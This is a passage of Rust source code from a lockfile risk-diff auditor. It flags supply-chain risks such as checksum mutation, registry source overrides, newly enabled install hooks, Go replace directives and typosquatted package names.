use crate::archive::{
    compute_go_dirhash_h1, diff_archive_hooks, diff_artifact_hooks, inspect_archive,
    ArchiveInspection, HookDelta,
};
use crate::model::{
    dependency_confusion_name_key, AuditReport, ChecksumKind, Ecosystem, Finding, GoSumdbCheck,
    GraphDiff, LockfileGraph, MutatedPackage, PackageNode, PackageRisk, PackageSource,
    RegistryFamily, RuleId, Severity, TransparencyMode, TransparencyReport, Verdict,
    VersionDirection,
};
use crate::model::{ArchiveCoverage, ArtifactChecksum};
use crate::parsers::go_sum::is_local_replace_path;
use crate::parsers::pnpm_lock::{matches_npm_registry_tarball_layout, OFFICIAL_NPM_HOSTS};
use crate::time_util::{format_rfc3339_utc, parse_rfc3339_utc};
use crate::transparency::{
    artifact_file_name, verify_go_sumdb_proof, ArchiveTarget, EvidenceError, EvidenceOrigin,
    EvidenceProvider, EvidenceRequest, RegistryPackageMeta,
};
use crate::transparency::{count_plan_ops, MAX_ARCHIVE_CANDIDATES};
use crate::typosquat::{DlScratch, TyposquatIndex};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap, HashSet};

/// Tunable rule evaluation options (optionally adjusted by a `lockfile-risk-diff.toml` policy).
#[derive(Debug, Clone)]
pub struct AuditOptions {
    pub lockfile_path: String,
    pub fail_on: Option<Severity>,
    pub evaluated_at_unix: i64,
    pub freshness_days: u64,
    pub fanout_threshold: usize,
    pub transparency_mode: TransparencyMode,
    pub extra_corpus: Vec<String>,
    /// Additional trusted Go SumDB verifier keys (`name+hash+key`) beyond the pinned official key.
    pub sumdb_keys: Vec<String>,
    /// Custom registry hosts (or URLs) treated as trusted: no `LRD-002` source-override findings.
    pub trusted_registries: Vec<String>,
    /// `fail_on` was set explicitly by the caller (e.g. CLI flag) and must not be overridden by policy.
    pub fail_on_explicit: bool,
    /// `freshness_days` was set explicitly by the caller and must not be overridden by policy.
    pub freshness_days_explicit: bool,
}

impl AuditOptions {
    pub fn new(lockfile_path: impl Into<String>, evaluated_at_unix: i64) -> Self {
        Self {
            lockfile_path: lockfile_path.into(),
            fail_on: Some(Severity::High),
            evaluated_at_unix,
            freshness_days: 7,
            fanout_threshold: 10,
            transparency_mode: TransparencyMode::Offline,
            extra_corpus: Vec::new(),
            sumdb_keys: Vec::new(),
            trusted_registries: Vec::new(),
            fail_on_explicit: false,
            freshness_days_explicit: false,
        }
    }
}

/// Evaluate structural lockfile diff rules (`LRD-001`, `LRD-002`, offline `LRD-003`, `LRD-009`..`LRD-012`).
pub fn evaluate_structural_rules(diff: &GraphDiff, opts: &AuditOptions) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lf = Some(opts.lockfile_path.clone());
    let mut emitted_conflicts: HashSet<(&str, &str, &str)> = HashSet::new();

    // 1. In-place mutations (same name & version)
    for m in &diff.mutated_in_place {
        if !m.checksum_changes.is_empty() {
            let evidence: Vec<String> = m
                .checksum_changes
                .iter()
                .map(|c| {
                    format!(
                        "artifact '{}' digest changed: {} -> {}",
                        c.artifact_key, c.old_value, c.new_value
                    )
                })
                .collect();
            findings.push(make_finding(
                RuleId::Lrd001,
                Severity::Critical,
                45,
                &m.new_node,
                format!(
                    "Atomic lockfile swap: checksum mutated in place for {}@{}",
                    m.new_node.key.name, m.new_node.key.version
                ),
                evidence,
                &m.intro_path,
                &lf,
            ));
        }

        let mut emitted_dep_confusion = false;
        let mut emitted_critical_lrd002 = false;
        if m.source_changed {
            let handled_by_switch = check_registry_host_switch(
                &m.old_node.source,
                &m.new_node,
                &m.intro_path,
                &lf,
                opts,
                true,
                &mut findings,
                &mut emitted_dep_confusion,
            );
            if handled_by_switch
                && findings.last().is_some_and(|f| {
                    f.rule_id == RuleId::Lrd002
                        && f.severity == Severity::Critical
                        && f.package_name == m.new_node.key.name
                })
            {
                emitted_critical_lrd002 = true;
            }
            if !handled_by_switch
                && !m.new_node.source.is_official_or_workspace()
                && !is_trusted_registry_node(&m.new_node, &opts.trusted_registries)
            {
                // A switch to a local path/directory is Medium; a new revision (or HTTPS->HTTP
                // downgrade) of the same git repository is High; an insecure http:// switch is
                // floored at High and NEVER downgraded below its in-place HTTPS-equivalent
                // severity (so switching from an official registry to git+http://, http:// custom
                // registry, untrusted http:// tarball, or mismatched tarball remains Critical);
                // other redirects to non-official remote sources stay Critical.
                let same_git_repo = matches!(
                    (&m.old_node.source, &m.new_node.source),
                    (PackageSource::Git { url: a, .. }, PackageSource::Git { url: b, .. })
                        if same_git_repo_ignoring_http_scheme(a, b)
                );
                let insecure_http =
                    source_url(&m.new_node.source).is_some_and(is_insecure_http_url);
                let was_https = source_url(&m.old_node.source).is_some_and(is_https_url);
                let https_sev = https_equivalent_source_severity(&m.new_node, opts);
                let (severity, weight) = if matches!(m.new_node.source, PackageSource::Path { .. })
                {
                    (Severity::Medium, 20)
                } else if same_git_repo {
                    (Severity::High, 35)
                } else if insecure_http {
                    if https_sev.is_none() {
                        (Severity::High, 35)
                    } else {
                        match https_sev {
                            Some((Severity::Critical, w, _)) => (Severity::Critical, w),
                            _ => (Severity::Critical, 45),
                        }
                    }
                } else {
                    (Severity::Critical, 45)
                };
                if severity == Severity::Critical {
                    emitted_critical_lrd002 = true;
                }
                let summary = if insecure_http && was_https && severity == Severity::High {
                    format!(
                        "HTTPS-to-HTTP transport downgrade in place for {}@{}: {} -> {}",
                        m.new_node.key.name,
                        m.new_node.key.version,
                        m.old_node.source.describe(),
                        m.new_node.source.describe()
                    )
                } else if same_git_repo {
                    format!(
                        "Git revision changed in place for {}@{}: {} -> {}",
                        m.new_node.key.name,
                        m.new_node.key.version,
                        m.old_node.source.describe(),
                        m.new_node.source.describe()
                    )
                } else if insecure_http && was_https {
                    format!(
                        "Source origin overridden in place (plaintext HTTP) for {}@{}: {} -> {}",
                        m.new_node.key.name,
                        m.new_node.key.version,
                        m.old_node.source.describe(),
                        m.new_node.source.describe()
                    )
                } else {
                    format!(
                        "Source origin overridden in place for {}@{}: {} -> {}",
                        m.new_node.key.name,
                        m.new_node.key.version,
                        m.old_node.source.describe(),
                        m.new_node.source.describe()
                    )
                };
                let mut ev = vec![
                    format!("old source: {}", m.old_node.source.describe()),
                    format!("new source: {}", m.new_node.source.describe()),
                ];
                if let Some(ref mismatch) = m.new_node.flags.tarball_name_mismatch {
                    ev.push(mismatch.clone());
                }
                findings.push(make_finding(
                    RuleId::Lrd002,
                    severity,
                    weight,
                    &m.new_node,
                    summary,
                    ev,
                    &m.intro_path,
                    &lf,
                ));
            }
        }
        if !emitted_critical_lrd002 {
            if let Some(ref mismatch) = m.new_node.flags.tarball_name_mismatch {
                findings.push(make_finding(
                    RuleId::Lrd002,
                    Severity::Critical,
                    45,
                    &m.new_node,
                    format!(
                        "Tarball package-name/version mismatch on {}@{}",
                        m.new_node.key.name, m.new_node.key.version
                    ),
                    vec![mismatch.clone()],
                    &m.intro_path,
                    &lf,
                ));
            }
        }
        if !emitted_dep_confusion {
            check_dependency_confusion_collision(
                &m.new_node,
                diff,
                &m.intro_path,
                &lf,
                &mut findings,
            );
        }

        check_node_external_artifacts(&m.new_node, &m.intro_path, &lf, &mut findings);
        check_node_conflicting_hashes(
            &m.new_node,
            Some(&m.old_node.flags.conflicting_hashes),
            &m.intro_path,
            &lf,
            &mut emitted_conflicts,
            &mut findings,
        );
        if m.checksums_removed.is_empty() {
            // Same rule (and exemptions: git, tarball, path and workspace sources) as for
            // added packages, so e.g. a path -> registry switch without hashes is flagged.
            check_missing_checksum(&m.new_node, &m.intro_path, &lf, opts, &mut findings);
        } else {
            check_removed_checksums(m, &lf, &mut findings);
        }

        // A source that becomes an unpinned git reference (from a pinned commit or from any
        // non-git source) is evaluated like a newly added unpinned reference.
        let was_unpinned_git =
            matches!(m.old_node.source, PackageSource::Git { pinned: false, .. });
        if m.source_changed && !was_unpinned_git {
            check_node_unpinned_git(&m.new_node, &m.intro_path, &lf, &mut findings);
        }

        if m.old_node.flags.has_wheels && m.new_node.flags.sdist_only {
            findings.push(make_finding(
                RuleId::Lrd012,
                Severity::High,
                25,
                &m.new_node,
                format!(
                    "Wheel-to-sdist downgrade for {}@{}: binary wheels removed, forcing install-time build execution",
                    m.new_node.key.name, m.new_node.key.version
                ),
                vec!["old entry provided binary wheels; new entry has sdist only".to_string()],
                &m.intro_path,
                &lf,
            ));
        }

        if !m.old_node.flags.requires_build && m.new_node.flags.requires_build {
            let (flag_name, eco_label) = match m.new_node.key.ecosystem {
                Ecosystem::Npm => ("hasInstallScript", "npm"),
                _ => ("requiresBuild", "pnpm"),
            };
            findings.push(make_finding(
                RuleId::Lrd003,
                Severity::High,
                30,
                &m.new_node,
                format!(
                    "Lockfile marks newly enabled build/install lifecycle hook (`{flag_name}: true`) on {}@{}",
                    m.new_node.key.name, m.new_node.key.version
                ),
                vec![format!("{eco_label} lockfile flag `{flag_name}` flipped false -> true")],
                &m.intro_path,
                &lf,
            ));
        }
    }

    // 2. Newly added packages
    for a in &diff.added {
        let node = &a.node;
        check_node_source_override(node, &a.intro_path, &lf, opts, &mut findings);
        check_dependency_confusion_collision(node, diff, &a.intro_path, &lf, &mut findings);
        check_node_external_artifacts(node, &a.intro_path, &lf, &mut findings);
        check_node_conflicting_hashes(
            node,
            None,
            &a.intro_path,
            &lf,
            &mut emitted_conflicts,
            &mut findings,
        );
        check_node_unpinned_or_pseudo(node, &a.intro_path, &lf, &mut findings);
        check_missing_checksum(node, &a.intro_path, &lf, opts, &mut findings);

        if node.flags.requires_build {
            let (flag_name, eco_label) = match node.key.ecosystem {
                Ecosystem::Npm => ("hasInstallScript", "npm"),
                _ => ("requiresBuild", "pnpm"),
            };
            findings.push(make_finding(
                RuleId::Lrd003,
                Severity::High,
                30,
                node,
                format!(
                    "Newly added package {}@{} requires install-time build execution (`{flag_name}: true`)",
                    node.key.name, node.key.version
                ),
                vec![format!(
                    "{eco_label} lockfile sets `{flag_name}: true` on newly added package"
                )],
                &a.intro_path,
                &lf,
            ));
        }
    }

    // 3. Updated packages (version changed)
    for u in &diff.updated {
        let primary_new = match u.new_nodes.first() {
            Some(n) => n,
            None => continue,
        };
        let old_vers: Vec<&str> = u.old_nodes.iter().map(|n| n.key.version.as_str()).collect();
        let new_vers: Vec<&str> = u.new_nodes.iter().map(|n| n.key.version.as_str()).collect();

        if u.direction == VersionDirection::Downgrade {
            findings.push(make_finding(
                RuleId::Lrd009,
                Severity::Medium,
                15,
                primary_new,
                format!(
                    "Version downgrade for {}: {} -> {}",
                    u.name,
                    old_vers.join(", "),
                    new_vers.join(", ")
                ),
                vec![format!(
                    "{} downgraded to {}",
                    old_vers.join(","),
                    new_vers.join(",")
                )],
                &u.intro_path,
                &lf,
            ));
        }

        if u.is_patch_or_minor && u.transitive_fanout >= opts.fanout_threshold {
            findings.push(make_finding(
                RuleId::Lrd010,
                Severity::Medium,
                15,
                primary_new,
                format!(
                    "Patch/minor bump of {} ({} -> {}) pulled in {} new transitive dependencies",
                    u.name,
                    old_vers.join(", "),
                    new_vers.join(", "),
                    u.transitive_fanout
                ),
                vec![format!(
                    "transitive_fanout={} >= threshold={}",
                    u.transitive_fanout, opts.fanout_threshold
                )],
                &u.intro_path,
                &lf,
            ));
        }

        let old_had_wheels = u.old_nodes.iter().any(|n| n.flags.has_wheels);
        let old_required_build = u.old_nodes.iter().any(|n| n.flags.requires_build);

        for nn in &u.new_nodes {
            let mut handled_by_switch = false;
            let mut emitted_dep_confusion = false;
            for on in &u.old_nodes {
                if on.source.canonical_key() != nn.source.canonical_key()
                    && check_registry_host_switch(
                        &on.source,
                        nn,
                        &u.intro_path,
                        &lf,
                        opts,
                        false,
                        &mut findings,
                        &mut emitted_dep_confusion,
                    )
                {
                    handled_by_switch = true;
                }
            }
            if !handled_by_switch {
                check_node_source_override(nn, &u.intro_path, &lf, opts, &mut findings);
            }
            if !emitted_dep_confusion {
                check_dependency_confusion_collision(nn, diff, &u.intro_path, &lf, &mut findings);
            }
            check_node_external_artifacts(nn, &u.intro_path, &lf, &mut findings);
            check_node_conflicting_hashes(
                nn,
                None,
                &u.intro_path,
                &lf,
                &mut emitted_conflicts,
                &mut findings,
            );
            check_node_unpinned_or_pseudo(nn, &u.intro_path, &lf, &mut findings);
            check_missing_checksum(nn, &u.intro_path, &lf, opts, &mut findings);

            if old_had_wheels && nn.flags.sdist_only {
                findings.push(make_finding(
                    RuleId::Lrd012,
                    Severity::High,
                    25,
                    nn,
                    format!(
                        "Wheel-to-sdist downgrade on {}@{} ({} -> {})",
                        nn.key.name,
                        nn.key.version,
                        old_vers.join(", "),
                        nn.key.version
                    ),
                    vec![
                        "previous version shipped binary wheels; new version has sdist only"
                            .to_string(),
                    ],
                    &u.intro_path,
                    &lf,
                ));
            }

            if !old_required_build && nn.flags.requires_build {
                let (flag_name, eco_label) = match nn.key.ecosystem {
                    Ecosystem::Npm => ("hasInstallScript", "npm"),
                    _ => ("requiresBuild", "pnpm"),
                };
                findings.push(make_finding(
                    RuleId::Lrd003,
                    Severity::High,
                    30,
                    nn,
                    format!(
                        "Version bump of {} ({} -> {}) newly enabled `{flag_name}: true`",
                        nn.key.name,
                        old_vers.join(", "),
                        nn.key.version
                    ),
                    vec![format!(
                        "{eco_label} lockfile flag `{flag_name}` flipped false -> true"
                    )],
                    &u.intro_path,
                    &lf,
                ));
            }
        }
    }

    // 4. Go: replace directives introduced or retargeted in go.mod. A module replace makes the
    //    build fetch a different module; a local path replace adds no go.sum lines at all, so
    //    this is the only place either is visible.
    for change in &diff.replace_changes {
        let r = &change.new;
        let local = is_local_replace_path(&r.new_path);
        let (severity, weight) = if local {
            (Severity::Medium, 20)
        } else {
            (Severity::High, 35)
        };
        let action = if change.activated_for.is_some() {
            "activated by a requirement change"
        } else if change.old.is_some() {
            "changed"
        } else {
            "introduced"
        };
        let mut evidence = vec![format!("head go.mod: replace {}", r.describe())];
        if let Some(old) = &change.old {
            evidence.push(format!("base go.mod: replace {}", old.describe()));
        }
        if let Some(sel) = &change.activated_for {
            let require = |side: &str, req: Option<&crate::model::GoRequirement>| match req {
                Some(q) => format!("{side} go.mod: require {} {}", sel.module, q.version),
                None => format!("{side} go.mod: no requirement on {}", sel.module),
            };
            evidence.push(require("base", sel.old.as_ref()));
            evidence.push(require("head", sel.new.as_ref()));
            evidence.push(
                "the directive is unchanged, but it now applies to the required version, so the build uses the replacement"
                    .to_string(),
            );
        }
        if local {
            evidence.push(
                "local path replace: module source comes from the working tree and has no go.sum hash"
                    .to_string(),
            );
        }
        findings.push(Finding {
            rule_id: RuleId::Lrd002,
            severity,
            weight,
            ecosystem: diff.ecosystem,
            package_name: r.old_path.clone(),
            package_version: r.old_version.clone().unwrap_or_default(),
            summary: format!("go.mod replace directive {action}: {}", r.describe()),
            evidence,
            intro_path: vec![r.old_path.clone()],
            intro_path_lines: vec![None],
            line: None,
            lockfile_path: lf.clone(),
            suppressed: false,
            suppression_reason: None,
            non_suppressible: false,
        });
    }

    findings
}

/// Aggregate typosquat screening budget per audit: candidate comparisons plus
/// Damerau-Levenshtein DP cells.
pub const TYPOSQUAT_WORK_BUDGET: u64 = 5_000_000;

/// Evaluate `LRD-008` typosquatting against the embedded ecosystem corpus, optional custom corpus,
/// and existing sibling packages in the base lockfile, within [`TYPOSQUAT_WORK_BUDGET`]. A
/// budget overrun is not reported; use [`evaluate_typosquat_rules_with_budget`] for warnings.
pub fn evaluate_typosquat_rules(
    base: &LockfileGraph,
    diff: &GraphDiff,
    opts: &AuditOptions,
) -> Vec<Finding> {
    evaluate_typosquat_rules_with_budget(base, diff, opts, TYPOSQUAT_WORK_BUDGET, &mut Vec::new())
}

/// [`evaluate_typosquat_rules`] with an explicit aggregate work budget. When it is reached,
/// screening stops and a warning names how many newly added packages were not screened.
pub fn evaluate_typosquat_rules_with_budget(
    base: &LockfileGraph,
    diff: &GraphDiff,
    opts: &AuditOptions,
    budget: u64,
    warnings: &mut Vec<String>,
) -> Vec<Finding> {
    let siblings: Vec<String> = base
        .nodes
        .values()
        .filter(|n| !matches!(n.source, PackageSource::Workspace))
        .map(|n| n.key.name.clone())
        .collect();

    let index = TyposquatIndex::build(diff.ecosystem, &siblings, &opts.extra_corpus);
    let mut scratch = DlScratch::with_budget(budget);
    let mut findings = Vec::new();
    let lf = Some(opts.lockfile_path.clone());

    let new_names: Vec<&crate::model::AddedPackage> =
        diff.added.iter().filter(|a| a.is_new_name).collect();
    let mut unscreened_dl = 0usize;
    let mut screened_cache: HashMap<(&str, bool), Option<crate::typosquat::TyposquatMatch>> =
        HashMap::new();
    let mut emitted_lrd008: HashSet<(&str, &str)> = HashSet::new();
    for added in &new_names {
        let is_registry_sourced = !matches!(
            added.node.source,
            PackageSource::Workspace | PackageSource::Path { .. }
        );
        let cache_key = (added.node.key.name.as_str(), is_registry_sourced);
        let hit = if let Some(cached) = screened_cache.get(&cache_key) {
            cached.clone()
        } else {
            // Linear O(len) checks (categorical non-ASCII/grammar, scope, delimiter, skeleton,
            // token permutation, affix) execute with bounded scope splits; DL screening runs under
            // `scratch`'s work budget.
            let computed = if let Some(fast) = index.check_fast_o_len_with_budget(
                &added.node.key.name,
                is_registry_sourced,
                &mut scratch,
            ) {
                Some(fast)
            } else if !scratch.budget_exhausted() {
                let dl = index.check_dl_with_budget(&added.node.key.name, &mut scratch);
                if scratch.budget_exhausted() {
                    unscreened_dl += 1;
                    None
                } else {
                    dl
                }
            } else {
                unscreened_dl += 1;
                None
            };
            screened_cache.insert(cache_key, computed.clone());
            computed
        };

        if let Some(hit) = hit {
            if !emitted_lrd008.insert((
                added.node.key.name.as_str(),
                added.node.key.version.as_str(),
            )) {
                continue;
            }
            let origin_label = if hit.from_repo_sibling {
                "existing repository dependency"
            } else {
                "popular ecosystem package"
            };
            let mut evidence = vec![
                format!("match_kind: {}", hit.kind.describe()),
                format!("protected_target: {} ({origin_label})", hit.target),
            ];
            if let Some(w) = hit.witness {
                evidence.push(format!("witness: {w}"));
            }
            let summary = if matches!(
                hit.kind,
                crate::typosquat::TyposquatKind::NonAsciiOrInvalidName
            ) {
                format!(
                    "Non-ASCII or invalid registry package name on {}@{} (target: '{}')",
                    added.node.key.name, added.node.key.version, hit.target
                )
            } else {
                format!(
                    "Potential typosquat: newly added {}@{} closely resembles {} '{}'",
                    added.node.key.name, added.node.key.version, origin_label, hit.target
                )
            };
            findings.push(make_finding(
                RuleId::Lrd008,
                Severity::High,
                35,
                &added.node,
                summary,
                evidence,
                &added.intro_path,
                &lf,
            ));
        }
    }

    if unscreened_dl > 0 {
        let msg = format!(
            "LRD-008 typosquat edit-distance screening stopped after its budget of {budget} comparison units; {unscreened_dl} newly added package(s) were not DL-screened (linear checks still ran)"
        );
        warnings.push(msg.clone());
        findings.push(Finding {
            rule_id: RuleId::Lrd014,
            severity: Severity::High,
            weight: 30,
            ecosystem: diff.ecosystem,
            package_name: "(typosquat-screening)".to_string(),
            package_version: "*".to_string(),
            summary: format!(
                "Incomplete typosquat screening: edit-distance budget ({budget}) exhausted with {unscreened_dl} unscreened package(s)"
            ),
            evidence: vec![msg],
            intro_path: Vec::new(),
            intro_path_lines: Vec::new(),
            line: None,
            lockfile_path: lf,
            suppressed: false,
            suppression_reason: None,
            non_suppressible: true,
        });
    }

    findings
}

/// Evaluate `LRD-003` archive hook deltas from inspected base & head archives for a specific node.
pub fn evaluate_archive_hook_delta(
    node: &PackageNode,
    base_inspection: Option<&ArchiveInspection>,
    head_inspection: &ArchiveInspection,
    intro_path: &[String],
    opts: &AuditOptions,
) -> Vec<Finding> {
    hook_delta_findings(
        node,
        diff_archive_hooks(base_inspection, head_inspection),
        intro_path,
        opts,
    )
}

/// `LRD-003` hook deltas for a version inspected as several artifacts; each head artifact is
/// compared with its counterpart in the base (see [`diff_artifact_hooks`]).
pub fn evaluate_artifact_hook_delta(
    node: &PackageNode,
    base_parts: Option<&[(String, ArchiveInspection)]>,
    head_parts: &[(String, ArchiveInspection)],
    intro_path: &[String],
    opts: &AuditOptions,
) -> Vec<Finding> {
    hook_delta_findings(
        node,
        diff_artifact_hooks(base_parts, head_parts),
        intro_path,
        opts,
    )
}

fn hook_delta_findings(
    node: &PackageNode,
    deltas: Vec<HookDelta>,
    intro_path: &[String],
    opts: &AuditOptions,
) -> Vec<Finding> {
    let lf = Some(opts.lockfile_path.clone());
    let mut findings = Vec::new();

    for delta in deltas {
        let mut evidence = vec![
            format!("hook_kind: {}", delta.hook.kind.as_str()),
            format!("location: {}", delta.hook.location),
            format!("detail: {}", delta.hook.detail),
        ];
        if let Some(ref artifact) = delta.artifact {
            evidence.push(format!("artifact: {artifact}"));
        }
        if !delta.hook.payload_indicators.is_empty() {
            evidence.push(format!(
                "payload_indicators: {}",
                delta.hook.payload_indicators.join(", ")
            ));
        }
        if let Some(ref prev) = delta.previous_fingerprint {
            evidence.push(format!(
                "content_sha256: {} -> {}",
                short_fingerprint(prev),
                short_fingerprint(&delta.hook.fingerprint)
            ));
        } else if !delta.hook.fingerprint.is_empty() {
            evidence.push(format!(
                "content_sha256: {}",
                short_fingerprint(&delta.hook.fingerprint)
            ));
        }
        let action = match (delta.is_update_introduction, &delta.previous_fingerprint) {
            (true, Some(_)) => "Modified content of existing",
            (true, None) => "Newly introduced",
            (false, _) => "Present on newly added package:",
        };
        findings.push(make_finding(
            RuleId::Lrd003,
            delta.severity,
            delta.weight,
            node,
            format!(
                "{action} {} in {}@{} ({})",
                delta.hook.kind.as_str(),
                node.key.name,
                node.key.version,
                delta.hook.location
            ),
            evidence,
            intro_path,
            &lf,
        ));
    }

    findings
}

/// First 16 hex digits of a content fingerprint, or `unknown` when it could not be computed.
fn short_fingerprint(fp: &str) -> String {
    if fp.is_empty() {
        "unknown".to_string()
    } else {
        fp.chars().take(16).collect()
    }
}

/// Evaluate provider-backed registry transparency (`LRD-004`), publish freshness (`LRD-005`),
/// maintainer/ownership shift (`LRD-006`), yanked/provenance regression (`LRD-007`),
/// and in-memory archive hook inspection (`LRD-003`) across all added, updated, and mutated packages.
pub fn evaluate_provider_rules(
    diff: &GraphDiff,
    provider: &dyn EvidenceProvider,
    opts: &AuditOptions,
    warnings: &mut Vec<String>,
) -> Vec<Finding> {
    let mut transparency = TransparencyReport::default();
    evaluate_provider_rules_detailed(diff, provider, opts, warnings, &mut transparency)
}

/// Maximum number of locked artifacts of one package version fetched for archive inspection
/// (e.g. the wheels and sdist of a PyPI release).
pub const MAX_ARCHIVES_PER_PACKAGE: usize = 8;

/// Evidence request for a locked node, carrying its origin; `None` for local path and
/// workspace packages, which have no registry evidence.
fn evidence_request(node: &PackageNode) -> Option<EvidenceRequest> {
    let origin = if node.key.ecosystem == Ecosystem::GoSum && node.flags.go_replace_target.is_some()
    {
        // go.sum records a non-local replacement under the replacement module path and
        // version, which the official module proxy and checksum database serve themselves.
        EvidenceOrigin::OfficialRegistry
    } else {
        EvidenceOrigin::from_source(&node.source)?
    };
    Some(EvidenceRequest::new(
        node.key.ecosystem,
        &node.key.name,
        &node.key.version,
        origin,
    ))
}

/// Label of the implicit single artifact of a node that locks no artifact checksum.
const IMPLICIT_ARTIFACT: &str = "archive";

/// Locked artifact names listed individually in one coverage message; the rest are counted.
const MAX_LISTED_ARTIFACTS: usize = 16;

/// One archive to fetch: the artifact key requested (also its label) and the
/// registry-provided URL, plus how many locked artifacts it stands for.
struct PlannedTarget {
    artifact: String,
    url: Option<String>,
    covers: usize,
}

/// Which archives of a node to fetch, and which locked artifacts will not be inspected.
/// Every locked artifact is accounted for individually: it is either covered by a target,
/// one of the artifacts the package-level archive may stand for, or listed as not inspected.
#[derive(Default)]
struct ArchivePlan {
    targets: Vec<PlannedTarget>,
    /// Locked artifacts with no artifact-specific archive or URL, for which the package-level
    /// (default) archive is fetched once and attributed to the one locked artifact it is
    /// (the only candidate, or the one whose locked digest matches its bytes).
    default_for: Vec<String>,
    default_url: Option<String>,
    /// Locked artifacts beyond [`MAX_ARCHIVES_PER_PACKAGE`] fetches.
    skipped: Vec<String>,
    /// Locked artifacts that match none of the registry's published files.
    unmatched: Vec<String>,
    /// Locked artifacts beyond [`MAX_ARCHIVE_CANDIDATES`], not considered at all.
    overflow: usize,
    /// All locked artifacts of the node (including `overflow`).
    total: usize,
}

/// Lazily built digest -> registry artifact key index over the release files with a URL
/// (at most [`MAX_ARCHIVE_CANDIDATES`] entries), so each locked artifact costs one lookup.
#[derive(Default)]
struct DigestIndex<'m> {
    exact: HashMap<&'m str, &'m str>,
    /// Lower-cased digests, for case-insensitive hex comparison (see [`digests_equal`]).
    lower: HashMap<String, &'m str>,
}

impl<'m> DigestIndex<'m> {
    fn new(m: &'m RegistryPackageMeta) -> Self {
        let mut idx = Self::default();
        for (rk, rv) in m
            .checksums
            .iter()
            .filter(|(rk, _)| m.artifact_urls.contains_key(*rk))
            .take(MAX_ARCHIVE_CANDIDATES)
        {
            count_plan_ops(1);
            idx.exact.entry(rv.as_str()).or_insert(rk.as_str());
            idx.lower
                .entry(rv.to_ascii_lowercase())
                .or_insert(rk.as_str());
        }
        idx
    }

    fn find(&self, ck: &ArtifactChecksum) -> Option<&'m str> {
        count_plan_ops(1);
        match ck.kind {
            ChecksumKind::Sha256Hex | ChecksumKind::Sha1Hex => {
                self.lower.get(&ck.value.to_ascii_lowercase()).copied()
            }
            _ => self.exact.get(ck.value.as_str()).copied(),
        }
    }
}

/// Whether a locked artifact's archive is inspectable (Go `go.mod` hashes are not archives).
fn is_archive_artifact(key: &str) -> bool {
    key != "go:mod"
}

/// Archive targets for the artifacts a node actually locks.
///
/// Planning considers at most [`MAX_ARCHIVE_CANDIDATES`] locked artifacts and does one set or
/// map lookup per artifact. When registry metadata lists per-artifact URLs (PyPI release
/// files), each locked artifact is matched by artifact key (filename) or by digest;
/// otherwise locked artifacts the provider holds specific archives for are requested by
/// artifact and the package-level registry archive is fetched once for the rest (see
/// [`ArchivePlan::default_for`]). At most [`MAX_ARCHIVES_PER_PACKAGE`] archives are fetched;
/// every other locked artifact is recorded as not inspected. Go entries without a
/// module-zip hash (`go.mod`-only lines) have no archive.
fn archive_targets(
    node: &PackageNode,
    meta: Option<&RegistryPackageMeta>,
    provider_artifacts: &HashSet<String>,
) -> ArchivePlan {
    if node.key.ecosystem == Ecosystem::GoSum && !node.checksums.contains_key("go:zip") {
        return ArchivePlan::default();
    }
    let mut plan = ArchivePlan {
        default_url: meta.and_then(|m| m.archive_url.clone()),
        ..ArchivePlan::default()
    };
    let locked: Vec<(&String, &ArtifactChecksum)> = node
        .checksums
        .iter()
        .filter(|(k, _)| is_archive_artifact(k))
        .collect();
    plan.total = locked.len();
    if locked.is_empty() {
        plan.total = 1;
        plan.default_for.push(IMPLICIT_ARTIFACT.to_string());
        return plan;
    }
    plan.overflow = locked.len().saturating_sub(MAX_ARCHIVE_CANDIDATES);
    let with_urls = meta.filter(|m| !m.artifact_urls.is_empty());
    let mut digest_index: Option<DigestIndex<'_>> = None;
    // Fetch budget: one per artifact-specific target, one for the package-level archive.
    let mut fetches = 0usize;
    let mut planned: HashMap<String, usize> = HashMap::new();
    for (key, ck) in locked.into_iter().take(MAX_ARCHIVE_CANDIDATES) {
        count_plan_ops(1);
        let (artifact, url) = match with_urls {
            Some(m) => {
                let hit = match m.artifact_urls.get_key_value(key.as_str()) {
                    Some((k, u)) => Some((k.as_str(), u)),
                    None => digest_index
                        .get_or_insert_with(|| DigestIndex::new(m))
                        .find(ck)
                        .and_then(|rk| m.artifact_urls.get(rk).map(|u| (rk, u))),
                };
                match hit {
                    Some((k, u)) => (k.to_string(), Some(u.clone())),
                    None => {
                        plan.unmatched.push(key.clone());
                        continue;
                    }
                }
            }
            None if provider_artifacts.contains(artifact_file_name(key)) => (key.clone(), None),
            None => {
                if plan.default_for.is_empty() {
                    if fetches >= MAX_ARCHIVES_PER_PACKAGE {
                        plan.skipped.push(key.clone());
                        continue;
                    }
                    fetches += 1;
                }
                plan.default_for.push(key.clone());
                continue;
            }
        };
        if let Some(&i) = planned.get(&artifact) {
            plan.targets[i].covers += 1;
            continue;
        }
        if fetches >= MAX_ARCHIVES_PER_PACKAGE {
            plan.skipped.push(key.clone());
            continue;
        }
        fetches += 1;
        planned.insert(artifact.clone(), plan.targets.len());
        plan.targets.push(PlannedTarget {
            artifact,
            url,
            covers: 1,
        });
    }
    plan
}

/// `names` joined for a message: at most [`MAX_LISTED_ARTIFACTS`] listed, the rest counted.
fn list_artifacts(names: &[String]) -> String {
    let mut out = names
        .iter()
        .take(MAX_LISTED_ARTIFACTS)
        .cloned()
        .collect::<Vec<_>>()
        .join(", ");
    if names.len() > MAX_LISTED_ARTIFACTS {
        out.push_str(&format!(" and {} more", names.len() - MAX_LISTED_ARTIFACTS));
    }
    out
}

/// Digests of one fetched archive, each computed at most once, for matching it against the
/// locked checksums of several artifacts.
struct ArchiveDigests<'b> {
    bytes: &'b [u8],
    sha256: Option<[u8; 32]>,
    sha512_b64: Option<String>,
}

impl<'b> ArchiveDigests<'b> {
    fn new(bytes: &'b [u8]) -> Self {
        Self {
            bytes,
            sha256: None,
            sha512_b64: None,
        }
    }

    /// Whether the archive is the artifact `ck` describes.
    fn matches(&mut self, ck: &ArtifactChecksum) -> bool {
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD;
        let bytes = self.bytes;
        match ck.kind {
            ChecksumKind::Sha256Hex => {
                let d = *self
                    .sha256
                    .get_or_insert_with(|| Sha256::digest(bytes).into());
                hex::decode(&ck.value).is_ok_and(|v| v == d)
            }
            ChecksumKind::Sha256Sri => {
                let d = *self
                    .sha256
                    .get_or_insert_with(|| Sha256::digest(bytes).into());
                ck.value
                    .strip_prefix("sha256-")
                    .and_then(|v| b64.decode(v).ok())
                    .is_some_and(|v| v == d)
            }
